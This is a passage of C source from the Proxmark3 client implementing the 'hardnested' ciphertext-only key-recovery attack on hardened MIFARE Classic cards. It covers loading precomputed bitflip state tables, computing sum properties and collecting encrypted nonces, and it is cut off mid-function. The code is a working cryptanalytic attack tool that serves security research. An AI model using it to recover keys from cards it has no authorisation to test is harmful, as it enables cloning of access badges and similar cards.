//-----------------------------------------------------------------------------
// Copyright (C) Proxmark3 contributors. See AUTHORS.md for details.
//
// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// See LICENSE.txt for the text of the license.
//-----------------------------------------------------------------------------
// Implements a card only attack based on crypto text (encrypted nonces
// received during a nested authentication) only. Unlike other card only
// attacks this doesn't rely on implementation errors but only on the
// inherent weaknesses of the crypto1 cypher. Described in
//   Carlo Meijer, Roel Verdult, "Ciphertext-only Cryptanalysis on Hardened
//   Mifare Classic Cards" in Proceedings of the 22nd ACM SIGSAC Conference on
//   Computer and Communications Security, 2015
//-----------------------------------------------------------------------------

#include "cmdhfmfhard.h"
#include <stdio.h>
#include <stdlib.h>
#include <inttypes.h>
#include <string.h>
#include <locale.h>
#include <math.h>
#include <time.h> // MingW
#include <lz4frame.h>
#include <bzlib.h>

#include "commonutil.h"  // ARRAYLEN
#include "comms.h"
#include "proxmark3.h"
#include "ui.h"
#include "util_posix.h"
#include "crapto1/crapto1.h"
#include "parity.h"
#include "hardnested_bruteforce.h"
#include "hardnested_bf_core.h"
#include "hardnested_bitarray_core.h"
#include "fileutils.h"
#include "mifare/mifarehost.h"

#define NUM_CHECK_BITFLIPS_THREADS      (num_CPUs())
#define NUM_REDUCTION_WORKING_THREADS   (num_CPUs())

// ignore bitflip arrays which have nearly only valid states
#define IGNORE_BITFLIP_THRESHOLD        0.9901

#define STATE_FILES_DIRECTORY           "hardnested_tables/"
#define STATE_FILE_TEMPLATE_RAW         "bitflip_%d_%03" PRIx16 "_states.bin"
#define STATE_FILE_TEMPLATE_LZ4         "bitflip_%d_%03" PRIx16 "_states.bin.lz4"
#define STATE_FILE_TEMPLATE_BZ2         "bitflip_%d_%03" PRIx16 "_states.bin.bz2"

#define DEBUG_KEY_ELIMINATION
// #define DEBUG_REDUCTION

// possible sum property values
static uint16_t sums[NUM_SUMS] = {
    0,   32,  56,  64,  80,  96,  104, 112,
    120, 128, 136, 144, 152, 160, 176, 192,
    200, 224, 256
};

// number of possible partial sum property values
#define NUM_PART_SUMS                  9

typedef enum {
    EVEN_STATE = 0,
    ODD_STATE = 1
} odd_even_t;

static uint32_t num_acquired_nonces = 0;
static uint64_t start_time = 0;
static uint16_t effective_bitflip[2][0x400];
static uint16_t num_effective_bitflips[2] = {0, 0};
static uint16_t all_effective_bitflip[0x400];
static uint16_t num_all_effective_bitflips = 0;
static uint16_t num_1st_byte_effective_bitflips = 0;
#define CHECK_1ST_BYTES 0x01
#define CHECK_2ND_BYTES 0x02
static uint8_t hardnested_stage = CHECK_1ST_BYTES;
static uint64_t known_target_key;
static uint32_t test_state[2] = {0, 0};
static float brute_force_per_second;

static void get_SIMD_instruction_set(char *instruction_set) {
    switch (GetSIMDInstrAuto()) {
#if defined(COMPILER_HAS_SIMD_AVX512)
        case SIMD_AVX512:
            strcpy(instruction_set, "AVX512F");
            break;
#endif
#if defined(COMPILER_HAS_SIMD_X86)
        case SIMD_AVX2:
            strcpy(instruction_set, "AVX2");
            break;
        case SIMD_AVX:
            strcpy(instruction_set, "AVX");
            break;
        case SIMD_SSE2:
            strcpy(instruction_set, "SSE2");
            break;
        case SIMD_MMX:
            strcpy(instruction_set, "MMX");
            break;
#endif
#if defined(COMPILER_HAS_SIMD_NEON)
        case SIMD_NEON:
            strcpy(instruction_set, "NEON");
            break;
#endif
        case SIMD_AUTO:
        case SIMD_NONE:
            strcpy(instruction_set, "no");
            break;
    }
}

// Count the bytes in CSI escape sequences (ESC '[' ... terminator in 0x40..0x7E)
// so a printf field width can be padded to compensate for non-printing bytes.
static size_t ansi_byte_count(const char *s) {
    size_t n = 0;
    if (s == NULL) {
        return 0;
    }
    while (*s) {
        if (s[0] == '\x1b' && s[1] == '[') {
            n += 2;
            s += 2;
            while (*s) {
                unsigned char c = (unsigned char) * s++;
                n++;
                if (c >= 0x40 && c <= 0x7E) {
                    break;
                }
            }
        } else {
            s++;
        }
    }
    return n;
}

static void print_progress_header(void) {
    char progress_text[128];
    char instr_set[12] = "";
    get_SIMD_instruction_set(instr_set);
    snprintf(progress_text, sizeof(progress_text), "Start using " _YELLOW_("%d") " threads and " _YELLOW_("%s") " SIMD core", num_CPUs(), instr_set);

    int col_w = (int)(55 + ansi_byte_count(progress_text));

    PrintAndLogEx(INFO, "---------+---------+---------------------------------------------------------+---------------------------+---------------");
    PrintAndLogEx(INFO, "         |         |                                                         | Expected to bruteforce    |");
    PrintAndLogEx(INFO, " Time    | #nonces | Activity                                                | #states                   | Estimated");
    PrintAndLogEx(INFO, "---------+---------+---------------------------------------------------------+---------------------------+---------------");
    PrintAndLogEx(INFO, "       0 |       0 | %-*s | %25s | %13s ", col_w, progress_text, "", "");
}

void hardnested_print_progress(uint32_t nonces, const char *activity, float brute_force, uint64_t min_diff_print_time) {

    static uint64_t last_print_time = 0;

    if (msclock() - last_print_time >= min_diff_print_time) {

        last_print_time = msclock();
        uint64_t total_time = msclock() - start_time;
        float brute_force_time = brute_force / brute_force_per_second;
        char brute_force_time_string[20];

        if (brute_force_time < 90) {
            snprintf(brute_force_time_string, sizeof(brute_force_time_string), "%2.0fs", brute_force_time);
        } else if (brute_force_time < 60 * 90) {
            snprintf(brute_force_time_string, sizeof(brute_force_time_string), "%2.0fmin", brute_force_time / 60);
        } else if (brute_force_time < 60 * 60 * 36) {
            snprintf(brute_force_time_string, sizeof(brute_force_time_string), "%2.0fh", brute_force_time / (60 * 60));
        } else {
            snprintf(brute_force_time_string, sizeof(brute_force_time_string), "%2.0fd", brute_force_time / (60 * 60 * 24));
        }

        int col_w = (int)(55 + ansi_byte_count(activity));

        PrintAndLogEx(INFO, " %7.0f | %7u | %-*s | %25.0f | %13s "
                      , (float)total_time / 1000.0
                      , nonces
                      , col_w, activity ? activity : ""
                      , brute_force
                      , brute_force_time_string
                     );
    }
}

void hardnested_print_key_found_progress(uint32_t nonces, const char *keystr) {
    uint64_t total_time = msclock() - start_time;

    PrintAndLogEx(INFO, " %7.0f | %7u | %-33s" _GREEN_("%22s") " | %25.0f | %13s "
                  , (float)total_time / 1000.0
                  , nonces
                  , "Brute force completed. Key found:"
                  , keystr ? keystr : ""
                  , 0.0
                  , "0s"
                 );
}

//////////////////////////////////////////////////////////////////////////////////////////////////////////////////
// bitarray functions

static inline void clear_bitarray24(uint32_t *bitarray) {
    memset(bitarray, 0x00, sizeof(uint32_t) * (1 << 19));
}

static inline void set_bitarray24(uint32_t *bitarray) {
    memset(bitarray, 0xff, sizeof(uint32_t) * (1 << 19));
}

static inline void set_bit24(uint32_t *bitarray, uint32_t index) {
    bitarray[index >> 5] |= 0x80000000 >> (index & 0x0000001f);
}

static inline uint32_t test_bit24(const uint32_t *bitarray, uint32_t index) {
    return bitarray[index >> 5] & (0x80000000 >> (index & 0x0000001f));
}

static inline uint32_t next_state(uint32_t *bitarray, uint32_t state) {
    if (++state == (1 << 24)) {
        return (1 << 24);
    }

    uint32_t index = state >> 5;
    uint_fast8_t bit = state & 0x1F;
    uint32_t line = bitarray[index] << bit;

    while (bit <= 0x1F) {
        if (line & 0x80000000) {
            return state;
        }
        state++;
        bit++;
        line <<= 1;
    }
    index++;
    while (state < (1 << 24) && bitarray[index] == 0x00000000) {
        index++;
        state += 0x20;
    }

    if (state >= (1 << 24)) {
        return (1 << 24);
    }
#if defined __GNUC__
    return state + __builtin_clz(bitarray[index]);
#else
    bit = 0x00;
    line = bitarray[index];
    while (bit <= 0x1F) {
        if (line & 0x80000000) {
            return state;
        }
        state++;
        bit++;
        line <<= 1;
    }
    return (1 << 24);
#endif
}


#define BITFLIP_2ND_BYTE 0x0200


//////////////////////////////////////////////////////////////////////////////////////////////////////////////////
// bitflip property bitarrays

static uint32_t *bitflip_bitarrays[2][0x400];
static uint32_t count_bitflip_bitarrays[2][0x400];

static int compare_count_bitflip_bitarrays(const void *b1, const void *b2) {
    uint64_t count1 = (uint64_t)count_bitflip_bitarrays[ODD_STATE][*(uint16_t *)b1] * count_bitflip_bitarrays[EVEN_STATE][*(uint16_t *)b1];
    uint64_t count2 = (uint64_t)count_bitflip_bitarrays[ODD_STATE][*(uint16_t *)b2] * count_bitflip_bitarrays[EVEN_STATE][*(uint16_t *)b2];
    return (count1 > count2) - (count2 > count1);
}


#define OUTPUT_BUFFER_LEN 80
#define INPUT_BUFFER_LEN 80

//----------------------------------------------------------------------------
// Initialize decompression of the respective bitflip_bitarray stream
//----------------------------------------------------------------------------
static void init_bunzip2(bz_stream *compressed_stream, char *input_buffer, uint32_t insize, char *output_buffer, uint32_t outsize) {

    // initialize bz_stream structure for bunzip2:
    compressed_stream->next_in = input_buffer;
    compressed_stream->avail_in = insize;
    compressed_stream->next_out = output_buffer;
    compressed_stream->avail_out = outsize;
    compressed_stream->bzalloc = NULL;
    compressed_stream->bzfree = NULL;

    BZ2_bzDecompressInit(compressed_stream, 0, 0);

}

#define STATE_FILE_NAME_LEN MAX(sizeof(STATE_FILE_TEMPLATE_RAW), MAX(sizeof(STATE_FILE_TEMPLATE_LZ4), sizeof(STATE_FILE_TEMPLATE_BZ2)))

// directory holding the bitflip state tables, kept after the first hit
static char *state_files_dir = NULL;

/** find_state_file
 * locate one bitflip state table. All ~2000 of them sit in the same directory, and
 * searching the configured default paths for every one of them costs seconds when
 * those paths are on a network or Windows mount, so only the first file is searched.
 */
static int find_state_file(char **foundpath, const char *template, odd_even_t odd_even, uint16_t bitflip) {
    char state_file_name[STATE_FILE_NAME_LEN];
    snprintf(state_file_name, sizeof(state_file_name), template, odd_even, bitflip);

    if (state_files_dir != NULL) {
        size_t pathsize = strlen(state_files_dir) + strlen(state_file_name) + 1;
        char *path = calloc(pathsize, sizeof(char));
        if (path == NULL) {
            return PM3_EMALLOC;
        }
        snprintf(path, pathsize, "%s%s", state_files_dir, state_file_name);
        if (fileExists(path)) {
            *foundpath = path;
            return PM3_SUCCESS;
        }
        free(path);
        return PM3_EFILE;
    }

    char state_files_path[sizeof(STATE_FILES_DIRECTORY) + sizeof(state_file_name)];
    snprintf(state_files_path, sizeof(state_files_path), "%s%s", STATE_FILES_DIRECTORY, state_file_name);
    if (searchFile(foundpath, RESOURCES_SUBDIR, state_files_path, "", true) != PM3_SUCCESS) {
        return PM3_EFILE;
    }

    char *sep = strrchr(*foundpath, PATHSEP[0]);
    if (sep != NULL) {
        size_t dirlen = sep - *foundpath + 1;
        state_files_dir = calloc(dirlen + 1, sizeof(char));
        if (state_files_dir != NULL) {
            memcpy(state_files_dir, *foundpath, dirlen);
        }
    }
    return PM3_SUCCESS;
}

static void init_bitflip_bitarrays(void) {
#if defined (DEBUG_REDUCTION)
    uint8_t line = 0;
#endif
    uint64_t init_bitflip_bitarrays_starttime = msclock();

    char state_file_name[FILE_PATH_SIZE] = {0};
    uint16_t nraw = 0, nlz4 = 0, nbz2 = 0;
    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        num_effective_bitflips[odd_even] = 0;
        for (uint16_t bitflip = 0x001; bitflip < 0x400; bitflip++) {
            bool open_uncompressed = false;
            bool open_lz4compressed = false;
            bool open_bz2compressed = false;

            bitflip_bitarrays[odd_even][bitflip] = NULL;
            count_bitflip_bitarrays[odd_even][bitflip] = 1 << 24;

            char *path = NULL;
            if (find_state_file(&path, STATE_FILE_TEMPLATE_RAW, odd_even, bitflip) == PM3_SUCCESS) {
                open_uncompressed = true;
            } else if (find_state_file(&path, STATE_FILE_TEMPLATE_LZ4, odd_even, bitflip) == PM3_SUCCESS) {
                open_lz4compressed = true;
            } else if (find_state_file(&path, STATE_FILE_TEMPLATE_BZ2, odd_even, bitflip) == PM3_SUCCESS) {
                open_bz2compressed = true;
            } else {
                continue;
            }
            snprintf(state_file_name, sizeof(state_file_name), "%s", path);

            uint8_t *filedata = NULL;
            size_t filesize = 0;
            int lres = loadFile_safeEx(path, "", (void **)&filedata, &filesize, false);
            free(path);
            if (lres != PM3_SUCCESS) {
                continue;
            }

            if (open_uncompressed) {

                uint32_t count = 0;
                // bitset is 2^19 words, a bigger file would overrun it
                if ((filesize < sizeof(count)) || (filesize - sizeof(count) > sizeof(uint32_t) * (1 << 19))) {
                    PrintAndLogEx(ERR, "File read error with %s. Aborting...\n", state_file_name);
                    free(filedata);
                    exit(5);
                }
                memcpy(&count, filedata, sizeof(count));

                if ((float)count / (1 << 24) < IGNORE_BITFLIP_THRESHOLD) {
                    uint32_t *bitset = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
                    if (bitset == NULL) {
                        PrintAndLogEx(ERR, "Out of memory error in init_bitflip_statelists(). Aborting...\n");
                        free(filedata);
                        exit(4);
                    }

                    memcpy(bitset, filedata + sizeof(count), filesize - sizeof(count));

                    effective_bitflip[odd_even][num_effective_bitflips[odd_even]++] = bitflip;
                    bitflip_bitarrays[odd_even][bitflip] = bitset;
                    count_bitflip_bitarrays[odd_even][bitflip] = count;
#if defined (DEBUG_REDUCTION)
                    PrintAndLogEx(INFO, "( %03" PRIx16 " %s:%5.1f%% ) ", bitflip, odd_even ? "odd " : "even", (float)count / (1 << 24) * 100.0);
                    line++;
                    if (line == 8) {
                        PrintAndLogEx(NORMAL, "");
                        line = 0;
                    }
#endif
                }
                free(filedata);
                nraw++;
                continue;

            } else if (open_lz4compressed) {

                char *compressed_data = (char *)filedata;

                char *uncompressed_data = calloc((sizeof(uint32_t) * (1 << 19)) + sizeof(uint32_t), sizeof(uint8_t));
                if (uncompressed_data == NULL) {
                    PrintAndLogEx(ERR,   "Out of memory error in init_bitflip_statelists(). Aborting...\n");
                    free(compressed_data);
                    exit(4);
                }

                LZ4F_decompressionContext_t ctx;
                LZ4F_errorCode_t result = LZ4F_createDecompressionContext(&ctx, LZ4F_VERSION);
                if (LZ4F_isError(result)) {
                    PrintAndLogEx(ERR, "File read error with %s ( 3 ) Failed to create decompression context: %s. Aborting...\n", state_file_name, LZ4F_getErrorName(result));
                    free(compressed_data);
                    free(uncompressed_data);
                    exit(5);
                }

                size_t expected_output_size = (sizeof(uint32_t) * (1 << 19)) + sizeof(uint32_t);
                size_t consumed_input_size = filesize;
                size_t generated_output_size = expected_output_size;
                result = LZ4F_decompress(ctx, uncompressed_data, &generated_output_size, compressed_data, &consumed_input_size, NULL);

                LZ4F_freeDecompressionContext(ctx);
                free(compressed_data);

                if (LZ4F_isError(result)) {
                    PrintAndLogEx(ERR, "File read error with %s ( 3 ) %s. Aborting...\n", state_file_name, LZ4F_getErrorName(result));
                    free(uncompressed_data);
                    exit(5);
                }
                if (generated_output_size != expected_output_size) {
                    PrintAndLogEx(ERR, "File read error with %s ( 3 ) got %zu instead of %zu bytes. Aborting...\n", state_file_name, generated_output_size, expected_output_size);
                    free(uncompressed_data);
                    exit(5);
                }

                uint32_t count;
                memcpy(&count, uncompressed_data, sizeof(uint32_t));

                if ((float)count / (1 << 24) < IGNORE_BITFLIP_THRESHOLD) {
                    uint32_t *bitset = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
                    if (bitset == NULL) {
                        PrintAndLogEx(ERR, "Out of memory error in init_bitflip_statelists(). Aborting...\n");
                        free(uncompressed_data);
                        exit(4);
                    }
                    memcpy(bitset, uncompressed_data + sizeof(uint32_t), sizeof(uint32_t) * (1 << 19));
                    effective_bitflip[odd_even][num_effective_bitflips[odd_even]++] = bitflip;
                    bitflip_bitarrays[odd_even][bitflip] = bitset;
                    count_bitflip_bitarrays[odd_even][bitflip] = count;
#if defined (DEBUG_REDUCTION)
                    PrintAndLogEx(INFO, "( %03" PRIx16 " %s:%5.1f%% ) ", bitflip, odd_even ? "odd " : "even", (float)count / (1 << 24) * 100.0);
                    line++;
                    if (line == 8) {
                        PrintAndLogEx(NORMAL, "");
                        line = 0;
                    }
#endif
                }
                free(uncompressed_data);
                nlz4++;
                continue;
            } else if (open_bz2compressed) {

                uint32_t count = 0;
                bz_stream compressed_stream;
                init_bunzip2(&compressed_stream, (char *)filedata, (uint32_t)filesize, (char *)&count, sizeof(count));
                int res = BZ2_bzDecompress(&compressed_stream);
                if (res != BZ_OK) {
                    PrintAndLogEx(ERR, "Bunzip2 error. Aborting...\n");
                    BZ2_bzDecompressEnd(&compressed_stream);
                    exit(4);
                }
                if ((float)count / (1 << 24) < IGNORE_BITFLIP_THRESHOLD) {
                    uint32_t *bitset = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
                    if (bitset == NULL) {
                        PrintAndLogEx(ERR, "Out of memory error in init_bitflip_statelists(). Aborting...\n");
                        BZ2_bzDecompressEnd(&compressed_stream);
                        exit(4);
                    }
                    compressed_stream.next_out = (char *)bitset;
                    compressed_stream.avail_out = sizeof(uint32_t) * (1 << 19);
                    res = BZ2_bzDecompress(&compressed_stream);
                    if (res != BZ_OK && res != BZ_STREAM_END) {
                        PrintAndLogEx(ERR, "Bunzip2 error. Aborting...\n");
                        BZ2_bzDecompressEnd(&compressed_stream);
                        exit(4);
                    }
                    effective_bitflip[odd_even][num_effective_bitflips[odd_even]++] = bitflip;
                    bitflip_bitarrays[odd_even][bitflip] = bitset;
                    count_bitflip_bitarrays[odd_even][bitflip] = count;
#if defined (DEBUG_REDUCTION)
                    PrintAndLogEx(INFO, "( %03" PRIx16 " %s:%5.1f%% ) ", bitflip, odd_even ? "odd " : "even", (float)count / (1 << 24) * 100.0);
                    line++;
                    if (line == 8) {
                        PrintAndLogEx(NORMAL, "");
                        line = 0;
                    }
#endif
                }
                BZ2_bzDecompressEnd(&compressed_stream);
                free(filedata);
                nbz2++;
            }
        }
        effective_bitflip[odd_even][num_effective_bitflips[odd_even]] = 0x400; // EndOfList marker
    }
    {
        char progress_text[100];
        memset(progress_text, 0, sizeof(progress_text));
        snprintf(progress_text, sizeof(progress_text), "Loaded " _YELLOW_("%u") " RAW / " _YELLOW_("%u") " LZ4 / " _YELLOW_("%u") " BZ2 in %4"PRIu64" ms"
                 , nraw
                 , nlz4
                 , nbz2
                 , msclock() - init_bitflip_bitarrays_starttime
                );
        hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
    }
    uint16_t i = 0;
    uint16_t j = 0;
    num_all_effective_bitflips = 0;
    num_1st_byte_effective_bitflips = 0;
    while (i < num_effective_bitflips[EVEN_STATE] || j < num_effective_bitflips[ODD_STATE]) {
        if (effective_bitflip[EVEN_STATE][i] < effective_bitflip[ODD_STATE][j]) {
            all_effective_bitflip[num_all_effective_bitflips++] = effective_bitflip[EVEN_STATE][i];
            i++;
        } else if (effective_bitflip[EVEN_STATE][i] > effective_bitflip[ODD_STATE][j]) {
            all_effective_bitflip[num_all_effective_bitflips++] = effective_bitflip[ODD_STATE][j];
            j++;
        } else {
            all_effective_bitflip[num_all_effective_bitflips++] = effective_bitflip[EVEN_STATE][i];
            i++;
            j++;
        }
        if (!(all_effective_bitflip[num_all_effective_bitflips - 1] & BITFLIP_2ND_BYTE)) {
            num_1st_byte_effective_bitflips = num_all_effective_bitflips;
        }
    }
    qsort(all_effective_bitflip, num_1st_byte_effective_bitflips, sizeof(uint16_t), compare_count_bitflip_bitarrays);
#if defined (DEBUG_REDUCTION)
    PrintAndLogEx(INFO, "1st byte effective bitflips ( %d ): ", num_1st_byte_effective_bitflips);
    for (uint16_t i = 0; i < num_1st_byte_effective_bitflips; i++) {
        PrintAndLogEx(INFO, "%03x ",  all_effective_bitflip[i]);
    }
#endif
    qsort(all_effective_bitflip + num_1st_byte_effective_bitflips, num_all_effective_bitflips - num_1st_byte_effective_bitflips, sizeof(uint16_t), compare_count_bitflip_bitarrays);
#if defined (DEBUG_REDUCTION)
    PrintAndLogEx(INFO, "2nd byte effective bitflips ( %d ): ", num_all_effective_bitflips - num_1st_byte_effective_bitflips);
    for (uint16_t i = num_1st_byte_effective_bitflips; i < num_all_effective_bitflips; i++) {
        PrintAndLogEx(INFO, "%03x ",  all_effective_bitflip[i]);
    }
#endif
    {
        char progress_text[80];
        snprintf(progress_text, sizeof(progress_text), "Using %d precalculated bitflip state tables", num_all_effective_bitflips);
        hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
    }
}

static void free_bitflip_bitarrays(void) {
    free(state_files_dir);
    state_files_dir = NULL;

    for (int16_t bitflip = 0x3ff; bitflip > 0x000; bitflip--) {
        free_bitarray(bitflip_bitarrays[ODD_STATE][bitflip]);
    }
    for (int16_t bitflip = 0x3ff; bitflip > 0x000; bitflip--) {
        free_bitarray(bitflip_bitarrays[EVEN_STATE][bitflip]);
    }
}

//////////////////////////////////////////////////////////////////////////////////////////////////////////////////
// sum property bitarrays

static uint32_t *part_sum_a0_bitarrays[2][NUM_PART_SUMS];
static uint32_t *part_sum_a8_bitarrays[2][NUM_PART_SUMS];
static uint32_t *sum_a0_bitarrays[2][NUM_SUMS];

static uint16_t PartialSumProperty(uint32_t state, odd_even_t odd_even) {
    // the 16 four bit suffixes share prefixes, so walk them as a tree:
    // 31 filter() calls instead of one chain of 5 per suffix
    uint32_t st[16];
    uint16_t ps[16];
    st[0] = state;
    ps[0] = (odd_even == ODD_STATE) ? filter(state) : 0;

    uint16_t n = 1;
    for (uint16_t level = 0; level < 4; level++) {
        for (uint16_t k = n; k > 0; k--) {
            uint32_t s0 = st[k - 1] << 1;
            uint32_t s1 = s0 | 1;
            uint16_t p = ps[k - 1];
            st[2 * (k - 1)] = s0;
            ps[2 * (k - 1)] = p ^ filter(s0);
            st[2 * (k - 1) + 1] = s1;
            ps[2 * (k - 1) + 1] = p ^ filter(s1);
        }
        n *= 2;
    }

    uint16_t sum = 0;
    if (odd_even == ODD_STATE) {
        for (uint16_t k = 0; k < 16; k++) {
            sum += ps[k] ^ 1;   // XOR 1 cancelled out for the other 8 bits
        }
    } else {
        for (uint16_t k = 0; k < 16; k++) {
            sum += ps[k];
        }
    }
    return sum;
}

static void init_part_sum_bitarrays(void) {
    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        for (uint16_t part_sum_a0 = 0; part_sum_a0 < NUM_PART_SUMS; part_sum_a0++) {
            part_sum_a0_bitarrays[odd_even][part_sum_a0] = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
            if (part_sum_a0_bitarrays[odd_even][part_sum_a0] == NULL) {
                PrintAndLogEx(ERR, "Out of memory error in init_part_suma0_statelists(). Aborting...\n");
                exit(4);
            }
            clear_bitarray24(part_sum_a0_bitarrays[odd_even][part_sum_a0]);
        }
    }
    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        for (uint16_t part_sum_a8 = 0; part_sum_a8 < NUM_PART_SUMS; part_sum_a8++) {
            part_sum_a8_bitarrays[odd_even][part_sum_a8] = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
            if (part_sum_a8_bitarrays[odd_even][part_sum_a8] == NULL) {
                PrintAndLogEx(ERR, "Out of memory error in init_part_suma8_statelists(). Aborting...\n");
                exit(4);
            }
            clear_bitarray24(part_sum_a8_bitarrays[odd_even][part_sum_a8]);
        }
    }

    // one pass for both sums: PartialSumProperty() is the expensive part here.
    // a0 sets the 16 states state << 4 | 0..f, which is exactly one half word.
    // a8 sets state | 0..f << 20, the same pattern once per 2^20 bits, so fill
    // the lowest block and copy it up.
    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        for (uint32_t state = 0; state < (1 << 20); state++) {
            uint16_t part_sum = PartialSumProperty(state, odd_even) / 2;
            part_sum_a0_bitarrays[odd_even][part_sum][state >> 1] |= (state & 1) ? 0x0000ffff : 0xffff0000;
            set_bit24(part_sum_a8_bitarrays[odd_even][part_sum], state);
        }
        for (uint16_t part_sum = 0; part_sum < NUM_PART_SUMS; part_sum++) {
            uint32_t *bitarray = part_sum_a8_bitarrays[odd_even][part_sum];
            for (uint32_t high_bits = 1; high_bits < 1 << 4; high_bits++) {
                memcpy(bitarray + (high_bits << 15), bitarray, (1 << 15) * sizeof(uint32_t));
            }
        }
    }
}

static void free_part_sum_bitarrays(void) {
    for (int16_t part_sum_a8 = (NUM_PART_SUMS - 1); part_sum_a8 >= 0; part_sum_a8--) {
        free_bitarray(part_sum_a8_bitarrays[ODD_STATE][part_sum_a8]);
    }
    for (int16_t part_sum_a8 = (NUM_PART_SUMS - 1); part_sum_a8 >= 0; part_sum_a8--) {
        free_bitarray(part_sum_a8_bitarrays[EVEN_STATE][part_sum_a8]);
    }
    for (int16_t part_sum_a0 = (NUM_PART_SUMS - 1); part_sum_a0 >= 0; part_sum_a0--) {
        free_bitarray(part_sum_a0_bitarrays[ODD_STATE][part_sum_a0]);
    }
    for (int16_t part_sum_a0 = (NUM_PART_SUMS - 1); part_sum_a0 >= 0; part_sum_a0--) {
        free_bitarray(part_sum_a0_bitarrays[EVEN_STATE][part_sum_a0]);
    }
}

static void init_sum_bitarrays(void) {
    for (uint16_t sum_a0 = 0; sum_a0 < NUM_SUMS; sum_a0++) {
        for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
            sum_a0_bitarrays[odd_even][sum_a0] = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
            if (sum_a0_bitarrays[odd_even][sum_a0] == NULL) {
                PrintAndLogEx(ERR, "Out of memory error in init_sum_bitarrays(). Aborting...\n");
                exit(4);
            }
            clear_bitarray24(sum_a0_bitarrays[odd_even][sum_a0]);
        }
    }
    for (uint8_t p = 0; p < NUM_PART_SUMS; p++) {
        for (uint8_t q = 0; q < NUM_PART_SUMS; q++) {
            uint16_t sum_a0 = 2 * p * (16 - 2 * q) + (16 - 2 * p) * 2 * q;
            uint16_t sum_a0_idx = 0;
            while (sums[sum_a0_idx] != sum_a0) sum_a0_idx++;
            bitarray_OR(sum_a0_bitarrays[EVEN_STATE][sum_a0_idx], part_sum_a0_bitarrays[EVEN_STATE][q]);
            bitarray_OR(sum_a0_bitarrays[ODD_STATE][sum_a0_idx], part_sum_a0_bitarrays[ODD_STATE][p]);
        }
    }

}

static void free_sum_bitarrays(void) {
    for (int8_t sum_a0 = NUM_SUMS - 1; sum_a0 >= 0; sum_a0--) {
        free_bitarray(sum_a0_bitarrays[ODD_STATE][sum_a0]);
        free_bitarray(sum_a0_bitarrays[EVEN_STATE][sum_a0]);
    }
}

#ifdef DEBUG_KEY_ELIMINATION
static char failstr[250] = "";
#endif

// the probability that a random nonce has a Sum Property K
static const float p_K0[NUM_SUMS] = {
    0.0290, 0.0083, 0.0006, 0.0339, 0.0048, 0.0934, 0.0119, 0.0489,
    0.0602, 0.4180, 0.0602, 0.0489, 0.0119, 0.0934, 0.0048, 0.0339,
    0.0006, 0.0083, 0.0290
};
static float my_p_K[NUM_SUMS];
static const float *p_K;

static uint32_t cuid;
static noncelist_t nonces[256];
static uint8_t best_first_bytes[256];
static uint64_t maximum_states = 0;
static uint8_t best_first_byte_smallest_bitarray = 0;
static uint16_t first_byte_Sum = 0;     // sums[] index of Sum(a0), valid with CHECK_2ND_BYTES
static uint16_t first_byte_par_sum = 0; // Sum(a0) over the first bytes seen so far
static uint16_t first_byte_num = 0;
static bool write_stats = false;
// one test's line for hardnested_stats.txt
static char stats_line[512];
static uint32_t *all_bitflips_bitarray[2];
static uint32_t num_all_bitflips_bitarray[2];
static bool all_bitflips_bitarray_dirty[2];
static uint64_t last_sample_clock = 0;
static uint64_t sample_period = 0;
static uint64_t num_keys_tested = 0;

static void stats_add(const char *fmt, ...) __attribute__((format(PM3_PRINTF_FORMAT, 1, 2)));
static void stats_add(const char *fmt, ...) {
    size_t n = strlen(stats_line);
    va_list args;
    va_start(args, fmt);
    vsnprintf(stats_line + n, sizeof(stats_line) - n, fmt, args);
    va_end(args);
}
static statelist_t *candidates = NULL;

// first nonces, for the dictionary check
#define HARD_DICT_NONCES 20
static uint32_t dict_nt_enc[HARD_DICT_NONCES];
static uint8_t dict_par_enc[HARD_DICT_NONCES];
static uint16_t dict_num = 0;

static int add_nonce(uint32_t nonce_enc, uint8_t par_enc) {

    if (dict_num < HARD_DICT_NONCES) {
        dict_nt_enc[dict_num] = nonce_enc;
        dict_par_enc[dict_num++] = par_enc;
    }

    uint8_t first_byte = nonce_enc >> 24;
    noncelistentry_t *p1 = nonces[first_byte].first;
    noncelistentry_t *p2 = NULL;

    while (p1 != NULL && (p1->nonce_enc & 0x00ff0000) < (nonce_enc & 0x00ff0000)) {
        p2 = p1;
        p1 = p1->next;
    }

    if (p1 == NULL) {                                                            // need to add at the end of the list
        if (p2 == NULL) {                                                        // list is empty yet. Add first entry.
            p2 = nonces[first_byte].first = calloc(1, sizeof(noncelistentry_t));
            if (p2 == NULL) {
                PrintAndLogEx(WARNING, "Failed to allocate memory");
                return PM3_EMALLOC;
            }
            // first nonce with this 1st byte
            first_byte_num++;
            first_byte_par_sum += evenparity32((nonce_enc & 0xff000000) | (par_enc & 0x08));
        } else {                                                                 // add new entry at end of existing list.
            p2 = p2->next = calloc(1, sizeof(noncelistentry_t));
            if (p2 == NULL) {
                PrintAndLogEx(WARNING, "Failed to allocate memory");
                return PM3_EMALLOC;
            }
        }

    } else if ((p1->nonce_enc & 0x00ff0000) != (nonce_enc & 0x00ff0000)) {      // found distinct 2nd byte. Need to insert.

        noncelistentry_t *tmp = calloc(1, sizeof(noncelistentry_t));
        if (tmp == NULL) {
            PrintAndLogEx(WARNING, "Failed to allocate memory");
            return PM3_EMALLOC;
        }
        if (p2 == NULL) {
            nonces[first_byte].first = tmp;  // insert at head
